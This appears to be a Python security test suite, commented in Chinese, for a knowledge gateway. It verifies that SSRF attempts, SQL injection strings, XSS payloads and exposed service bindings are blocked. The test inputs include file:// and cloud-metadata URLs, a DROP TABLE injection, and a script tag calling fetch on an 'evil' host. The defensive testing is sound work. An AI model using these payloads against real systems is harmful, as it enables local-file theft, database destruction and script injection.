# -*- coding: utf-8 -*-
"""
安全测试套件：验证知识网关的攻防边界。
重点：搜索代理 SSRF（file:// 本地文件读取 / 内网探测）、SQL 注入、XSS 净化、
     服务绑定范围、类型混淆、无认证暴露。
"""

import unittest
import os
import sys
import json
import tempfile

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))

import testutils  # noqa: F401  触发 gateway/search_agent/molbase_patch 目录路径引导

from fetcher import fetch, _ssl_context
from sanitizer import Sanitizer

import contract_endpoints as ce_mod
from contract_endpoints import ContractEndpoints


class TestSSRF(unittest.TestCase):
    """搜索代理唯一出网点，必须拒绝 file:// 与非 http/https 协议，且拦截内网/回环/元数据地址。"""

    def setUp(self):
        # 构造一个含敏感标记的临时文件，模拟本机机密文件
        self._tmp = tempfile.NamedTemporaryFile("w", suffix=".txt", delete=False)
        self._marker = "SSRF_LOCAL_FILE_LEAK_92741"
        self._tmp.write(f"机密内容 {self._marker}\n")
        self._tmp.close()
        self._path = self._tmp.name

    def tearDown(self):
        try:
            os.unlink(self._path)
        except OSError:
            pass

    def test_fetch_rejects_file_protocol(self):
        # 三斜杠 file:/// 与 file://localhost 均需被协议白名单拦截，不得泄露本地文件
        for url in ("file:///" + self._path.replace("\\", "/"),
                    "file://localhost/" + self._path.replace("\\", "/")):
            status, body = fetch(url)
            self.assertEqual(status, 0, url)
            self.assertNotIn(self._marker, body, url)

    def test_fetch_rejects_loopback(self):
        status, body = fetch("http://127.0.0.1:8081/health")
        self.assertEqual(status, 0)  # 回环被黑名单拦截，不发起请求

    def test_fetch_rejects_private_lan(self):
        status, body = fetch("http://192.168.101.200/query")
        self.assertEqual(status, 0)  # 内网网段被拦截

    def test_fetch_rejects_metadata_ip(self):
        status, body = fetch("http://169.254.169.254/latest/meta-data/", timeout=2)
        self.assertEqual(status, 0)  # 链路本地/云元数据地址被拦截

    def test_fetch_rejects_localhost_name(self):
        status, body = fetch("http://localhost:8081/")
        self.assertEqual(status, 0)  # localhost 主机名被拦截


class TestSQLInjection(unittest.TestCase):
    """契约端点使用参数化 SQL，恶意 entry_id 不应注入。"""

    def setUp(self):
        self._tmp = tempfile.TemporaryDirectory()
        self._old = ce_mod.DB_PATH
        ce_mod.DB_PATH = os.path.join(self._tmp.name, "sec.db")
        self.ce = ContractEndpoints()

    def tearDown(self):
        self._tmp.cleanup()
        ce_mod.DB_PATH = self._old

    def test_get_injection_safe(self):
        r = self.ce.get("x' OR '1'='1")
        self.assertEqual(r["code"], 404)  # 参数化，无注入、无全表返回

    def test_memory_search_injection_safe(self):
        r = self.ce.memory_search("'; DROP TABLE memories; --")
        self.assertIn(r["code"], (0, 400))  # 作为普通字符串处理，不执行 DDL

    def test_update_injection_safe(self):
        # 先建一条，再用恶意 fields 更新，不应破坏表结构
        self.ce.memory_put("episodic", "s1", "内容", {})
        r = self.ce.update("不存在' OR '1'='1", {"title": "x"})
        self.assertEqual(r["code"], 404)


class TestXSSSanitize(unittest.TestCase):
    def setUp(self):
        self.s = Sanitizer()

    def test_script_injection_removed(self):
        out = self.s.sanitize('<script>fetch("http://evil/x")</script>正文')
        self.assertNotIn("<script", out)
        self.assertNotIn("fetch(", out)

    def test_event_handler_injection(self):
        out = self.s.sanitize('<img src=x onerror=alert(1)>')
        self.assertNotIn("onerror", out)

    def test_js_protocol_removed(self):
        out = self.s.sanitize('<a href="javascript:alert(1)">点我</a>')
        self.assertNotIn("javascript:", out)

    def test_data_uri_removed(self):
        out = self.s.sanitize('data:text/html;base64,PHNjcmlwdD4=')
        self.assertNotIn("data:text/html", out)


class TestBindingScope(unittest.TestCase):
    """静态检查服务绑定范围：出网点/网关应仅绑定回环，契约端点不应暴露 0.0.0.0。"""

    def _read(self, path):
        with open(path, "r", encoding="utf-8") as f:
            return f.read()

    def test_search_agent_binds_loopback(self):
        src = self._read(os.path.join(os.path.dirname(__file__), "..", "search_agent", "server.py"))
        self.assertIn("127.0.0.1", src)

    def test_gateway_binds_loopback(self):
        src = self._read(os.path.join(os.path.dirname(__file__), "..", "gateway", "server.py"))
        self.assertIn("127.0.0.1", src)

    def test_contract_endpoints_binding(self):
        # 修复后：契约端点绑定 127.0.0.1（回环），不再暴露 0.0.0.0 全网卡
        src = self._read(os.path.join(os.path.dirname(__file__), "..", "molbase_patch", "contract_endpoints.py"))
        self.assertIn('HTTPServer(("127.0.0.1", PORT)', src)
        self.assertNotIn('HTTPServer(("", PORT)', src)


if __name__ == "__main__":
    unittest.main(verbosity=2)
